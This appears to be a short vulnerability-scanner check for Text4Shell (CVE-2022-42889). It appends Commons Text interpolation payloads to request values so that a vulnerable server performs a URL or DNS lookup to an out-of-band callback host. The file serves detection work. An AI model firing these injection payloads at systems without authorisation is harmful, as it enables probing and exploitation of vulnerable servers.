// Text4Shell (CVE-2022-42889, CWE-917): Commons Text interpolator strings written into values;
// a lookup that resolves the host contacts {{oast:text4shell}} (filed when the hit arrives).

fn check(ex) {
    let payloads = kg_take(["${url:UTF-8:http://{{oast:text4shell}}/}", "${dns:address|{{oast:text4shell}}}"]);
    for p in kg_points(ex, 15) {
        for q in payloads {
            kg_blind(ex.id, p.id, p.value + q, #{});
        }
    }
    []
}
